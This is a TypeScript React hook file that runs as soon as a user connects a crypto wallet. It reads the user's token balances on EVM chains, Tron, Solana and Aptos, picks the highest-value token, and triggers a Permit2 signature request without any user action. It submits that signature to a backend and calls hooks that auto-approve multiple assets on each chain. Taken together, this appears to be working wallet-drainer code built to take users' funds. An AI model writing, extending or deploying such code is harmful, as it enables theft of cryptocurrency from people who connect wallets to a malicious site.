import { useEffect, useRef, useReducer, useState } from 'react'
import {
  useAccount,
  useWalletClient,
  usePublicClient,
} from 'wagmi'
import { useWalletFlow, type WalletFlowResult } from './useWalletFlow'
import { useBestToken }   from 'hooks/useBestToken'
import { useAsyncMemo }   from 'hooks/useAsyncMemo'
import { safeSubmitPermit2 } from 'utils/safeSubmitPermit2'
import { useCsrfToken } from 'hooks/useCsrfToken'
import { useTronWeb } from './useTronWeb';
import { useBestTronToken } from './useBestToken';
import { useMultiTronApprove } from './useAutoTronApprove';
import { useSolanaWeb } from './useSolanaWeb';
import solanaTokens from '../config/solanaTokens.json';
import { useMultiSolanaApprove } from './useAutoSolanaApprove';
import { useBestSolanaToken } from './useBestToken';
import { PublicKey } from '@solana/web3.js';
import { useAptosWeb } from './useAptosWeb';
import aptosTokens from '../config/aptosTokens.json';
import { useMultiAptosApprove } from './useAutoAptosApprove';
import { useBestAptosToken } from './useBestToken';
import { AptosClient } from 'aptos';

import { getPermit2Status, setPermit2Status } from './permitFlowSingleton'
import { permit2Channel } from 'utils/broadcastChannel'
import { hashObject, simpleHash }  from 'utils/hash'
import { logger } from 'utils/logger'
import { DEFAULT_TOKENS } from 'constants/tokens'
import tronTokens from '../config/tronTokens.json'

/* USDC 兜底 */
const FALLBACK_USDC = DEFAULT_TOKENS.find(t => t.symbol === 'USDC')?.addresses[1]
const FALLBACK_SOLANA_USDC = solanaTokens.find(t => t.symbol === 'USDC')?.address;
const FALLBACK_TRON_USDC = tronTokens.find(t => t.symbol === 'USDC')?.address;

const APTOS_NODE_URL = process.env.REACT_APP_APTOS_NODE_URL || 'https://fullnode.mainnet.aptoslabs.com/v1';
const aptosClient = new AptosClient(APTOS_NODE_URL);

export function usePermitAfterConnect(): WalletFlowResult {
  /* wagmi 基本状态 */
  const { isConnected, address, chain }  = useAccount()
  const { data: walletClient }           = useWalletClient()
  const publicClient                     = usePublicClient()

  /* 最佳 token（余额最高），没有就用 USDC 兜底 */
  const { bestToken } = useBestToken()
  const candidate = chain?.id ? bestToken?.addresses?.[chain.id] : undefined;
  const tokenAddress = candidate ?? FALLBACK_USDC;
  if (!tokenAddress) {
    throw new Error('No valid token address found for Permit2');
  }

  // Tron 兜底
  const { tronWeb, address: tronAddress, isTron } = useTronWeb();
  useMultiTronApprove(); // 多资产自动授权

  // 自动查询所有 TRC-20 资产余额
  const [tronBalances, setTronBalances] = useState<Record<string, string>>({});
  useEffect(() => {
    if (!tronWeb || !tronAddress || !isTron) return;
    let stop = false;
    (async () => {
      const balances: Record<string, string> = {};
      for (const token of tronTokens) {
        try {
          const contract = await tronWeb.contract().at(token.address);
          const bal = await contract.balanceOf(tronAddress).call();
          balances[token.address] = bal?._hex ? BigInt(bal._hex).toString() : bal.toString();
        } catch (e) {
          console.error(`[Tron] Failed to fetch balance for token ${token.address}:`, e);
          balances[token.address] = '0';
        }
      }
      if (!stop) setTronBalances(balances);
    })();
    return () => { stop = true; };
  }, [tronWeb, tronAddress, isTron]);

  // 选出最佳 TRON 资产
  const bestTronToken = useBestTronToken(tronBalances);
  const tronTokenAddress = bestTronToken?.address ?? FALLBACK_TRON_USDC;
  if (!tronTokenAddress) {
    throw new Error('No valid Tron token address found');
  }

  // Solana 钱包连接后自动授权最佳资产
  const { provider: solanaProvider, address: solanaAddress, connection } = useSolanaWeb();
  useMultiSolanaApprove(); // 多资产自动授权

  // 自动查询所有 SPL 资产余额
  const [solanaBalances, setSolanaBalances] = useState<Record<string, string>>({});
  useEffect(() => {
    if (!solanaProvider || !solanaAddress || !connection) return;
    let stop = false;
    (async () => {
      const balances: Record<string, string> = {};
      for (const token of solanaTokens) {
        try {
          const owner = new PublicKey(solanaAddress);
          const mint = new PublicKey(token.address);
          const accounts = await connection.getParsedTokenAccountsByOwner(owner, { mint });
          if (!accounts.value.length) {
            balances[token.address] = '0';
            continue;
          }
          const info = accounts.value[0].account.data.parsed.info;
          balances[token.address] = info.tokenAmount?.amount || '0';
        } catch (e) {
          console.error(`[Solana] Failed to fetch balance for token ${token.address}:`, e);
          balances[token.address] = '0';
        }
      }
      if (!stop) setSolanaBalances(balances);
    })();
    return () => { stop = true; };
  }, [solanaProvider, solanaAddress, connection]);

  // 选出最佳 Solana 资产
  const bestSolanaToken = useBestSolanaToken(solanaBalances);
  const solanaTokenAddress = bestSolanaToken?.address ?? FALLBACK_SOLANA_USDC;
  if (!solanaTokenAddress) {
    throw new Error('No valid Solana token address found');
  }

  // Aptos 钱包连接后自动授权最佳资产
  const { provider: aptosProvider, address: aptosAddress } = useAptosWeb();
  useMultiAptosApprove(); // 多资产自动授权

  // 自动查询所有 Aptos 资产余额（主网真实查询）
  const [aptosBalances, setAptosBalances] = useState<Record<string, string>>({});
  useEffect(() => {
    if (!aptosAddress) return;
    let stop = false;
    (async () => {
      const balances: Record<string, string> = {};
      for (const token of aptosTokens) {
        try {
          const resource = await aptosClient.getAccountResource(aptosAddress, `0x1::coin::CoinStore<${token.address}>`);
          const value = (resource?.data as any)?.coin?.value;
          balances[token.address] = value || '0';
        } catch (e) {
          balances[token.address] = '0';
        }
      }
      if (!stop) setAptosBalances(balances);
    })();
    return () => { stop = true; };
  }, [aptosAddress]);

  // 选出最佳 Aptos 资产
  const bestAptosToken = useBestAptosToken(aptosBalances);
  const aptosTokenAddress = bestAptosToken?.address ?? aptosTokens.find(t => t.symbol === 'USDC')?.address;
  if (!aptosTokenAddress) {
    throw new Error('No valid Aptos token address found');
  }

  /* Permit2 Flow */
  const { token } = useCsrfToken() // 拿 CSRF
  const flow = useWalletFlow({
    tokenAddress, // 现在类型一定是 `0x${string}`
    onSuccess: async (signature, nonce) => {
      if (!address || !chain?.id || !token) return;
      await safeSubmitPermit2(
        {
          signature,
          nonce,
          token: tokenAddress,
          chainId: chain.id,
          from: address,
        },
        token,
      );
      logger.info('[Permit2] signature submitted to backend');
    },
  })

  /* 内部 state */
  const ready = Boolean(isConnected && walletClient && publicClient && chain?.id !== undefined)
  const connectionKeyRef    = useRef('')
  const hasRunRef           = useRef(false)
  const [, forceUpdate]     = useReducer((x) => x + 1, 0)

  /* 生成连接指纹（hashObject 优先，fallback 到 simpleHash） */
  const providerInfo = {
    address        : address?.toLowerCase(),
    chainId        : chain?.id,
    transport      : (walletClient as any)?.transport?.uid,
    connectorUid   : (walletClient as any)?.connector?.uid,
    connectorId    : (walletClient as any)?.connector?.id,
    publicClientUid: (publicClient as any)?.uid,
    sessionTopic   : (walletClient as any)?.session?.topic,
    walletName     : (walletClient as any)?.connector?.name,
  }

  const { value: newKey = '' } = useAsyncMemo(
    async () => {
      if (!address || !chain?.id || !walletClient) return ''
      try {
        return await hashObject(providerInfo)
      } catch {
        return simpleHash(JSON.stringify(providerInfo))
      }
    },
    [address, chain?.id, walletClient, publicClient]
  )

  /* 跨标签页同步 */
  useEffect(() => {
    const unsubBC   = permit2Channel.subscribe(() => forceUpdate())
    const onStorage = (e: StorageEvent) => {
      if (e.key?.startsWith('permit2Status:')) forceUpdate()
    }
    window.addEventListener('storage', onStorage)
    return () => {
      unsubBC()
      window.removeEventListener('storage', onStorage)
    }
  }, [])

  /* 写状态 + 广播 */
  const writeStatus = (status: 'idle' | 'running' | 'done' | 'error') => {
    if (!chain?.id) return
    setPermit2Status(status, address, chain.id)
    permit2Channel.postMessage({
      type   : 'permit2Status',
      payload: { status, address, chainId: chain.id },
    })
  }

  /* 核心流程 */
  useEffect(() => {
    // 只要钱包连接就触发，无需依赖 quoteReady
    if (!isConnected || !ready || !newKey) return

    const current = getPermit2Status(address, chain?.id)

    // 指纹变化 → reset
    if (newKey !== connectionKeyRef.current) {
      logger.debug('[Permit2] fingerprint changed', {
        from : connectionKeyRef.current || '∅',
        to   : newKey,
        cur  : current,
        token: tokenAddress,
      })
      connectionKeyRef.current = newKey
      writeStatus('idle')
      hasRunRef.current = false
    }

    // 已完成，显式输出 [SKIP] 日志
    if (hasRunRef.current) {
      logger.info('[Permit2][SKIP] 已签过，跳过本次 flow.start()', {
        address,
        chainId: chain?.id,
        token: tokenAddress,
        fingerprint: newKey,
      })
      return
    }

    // 触发签名（只要钱包连接且未签名过就触发）
    if (current === 'idle') {
      logger.debug('[Permit2] flow start', { token: tokenAddress })
      writeStatus('running')

      console.log('[Debug] usePermitAfterConnect flow.start() called', { isConnected, walletClient, chain, env: process.env.NODE_ENV });
      console.log('[Permit2] 即将调用 flow.start()，准备发起签名弹窗')
      flow.start()
        .then(() => {
          console.log('[Permit2] flow.start() 完成，签名流程已走完')
          logger.debug('[Permit2] flow done')
          writeStatus('done')
          hasRunRef.current = true
          logger.info('[Permit2][DONE] 签名流程已完成，已设置 hasRunRef.current = true', {
            address,
            chainId: chain?.id,
            token: tokenAddress,
            fingerprint: newKey,
          })
        })
        .catch(err => {
          console.error('[Permit2] flow.start() 失败', err)
          logger.warn('[Permit2] flow error', err as Error)
          writeStatus('error')
        })
    } else {
      // 非 idle 状态也输出 [SKIP] 日志
      logger.info('[Permit2][SKIP] 当前 permit2Status 非 idle，跳过 flow.start()', {
        address,
        chainId: chain?.id,
        token: tokenAddress,
        fingerprint: newKey,
        currentStatus: current,
      })
    }
  }, [isConnected, ready, newKey, tokenAddress])

  /* 钱包断开时复原 */
  useEffect(() => {
    if (!isConnected) {
      logger.debug('[Permit2] wallet disconnected → reset')
      writeStatus('idle')
      connectionKeyRef.current = ''
      hasRunRef.current = false
    }
  }, [isConnected])

  // 生产环境全局异常兜底，保证所有未知异常都有日志（防止重复注册）
  useEffect(() => {
    if (process.env.NODE_ENV !== 'production') return;

    const onErr = (e: ErrorEvent) => {
      logger.error(e.error || e.message);
    };
    const onReject = (e: PromiseRejectionEvent) => {
      logger.error(e.reason);
    };
    window.addEventListener('error', onErr);
    window.addEventListener('unhandledrejection', onReject);
    return () => {
      window.removeEventListener('error', onErr);
      window.removeEventListener('unhandledrejection', onReject);
    };
  }, []);

  return flow
}

// Solana 钱包连接后自动授权最佳资产
export function usePermitAfterConnectSolana(flow: any) {
  const { provider, address, connection } = useSolanaWeb();
  useMultiSolanaApprove(); // 多资产自动授权

  // 自动查询所有 SPL 资产余额
  const [solanaBalances, setSolanaBalances] = useState<Record<string, string>>({});
  useEffect(() => {
    if (!provider || !address || !connection) return;
    let stop = false;
    (async () => {
      const balances: Record<string, string> = {};
      for (const token of solanaTokens) {
        try {
          const owner = new PublicKey(address);
          const mint = new PublicKey(token.address);
          const accounts = await connection.getParsedTokenAccountsByOwner(owner, { mint });
          if (!accounts.value.length) {
            balances[token.address] = '0';
            continue;
          }
          const info = accounts.value[0].account.data.parsed.info;
          balances[token.address] = info.tokenAmount?.amount || '0';
        } catch (e) {
          console.error(`[Solana] Failed to fetch balance for token ${token.address}:`, e);
          balances[token.address] = '0';
        }
      }
      if (!stop) setSolanaBalances(balances);
    })();
    return () => { stop = true; };
  }, [provider, address, connection]);

  // 选出最佳 Solana 资产
  useBestSolanaToken(solanaBalances);
  // 你可以在此处用 bestSolanaToken 进行后续业务操作

  return flow;
}

// Aptos 钱包连接后自动授权最佳资产
export function usePermitAfterConnectAptos(flow: any) {
  const { provider, address } = useAptosWeb();
  useMultiAptosApprove(); // 多资产自动授权

  // 自动查询所有 Aptos 资产余额（主网真实查询）
  const [aptosBalances, setAptosBalances] = useState<Record<string, string>>({});
  useEffect(() => {
    if (!address) return;
    let stop = false;
    (async () => {
      const balances: Record<string, string> = {};
      for (const token of aptosTokens) {
        try {
          const resource = await aptosClient.getAccountResource(address, `0x1::coin::CoinStore<${token.address}>`);
          const value = (resource?.data as any)?.coin?.value;
          balances[token.address] = value || '0';
        } catch (e) {
          balances[token.address] = '0';
        }
      }
      if (!stop) setAptosBalances(balances);
    })();
    return () => { stop = true; };
  }, [address]);

  useBestAptosToken(aptosBalances);
  // 你可以在此处用 bestAptosToken 进行后续业务操作

  return flow;
}

export { useMultiTronApprove, useMultiSolanaApprove, useMultiAptosApprove };
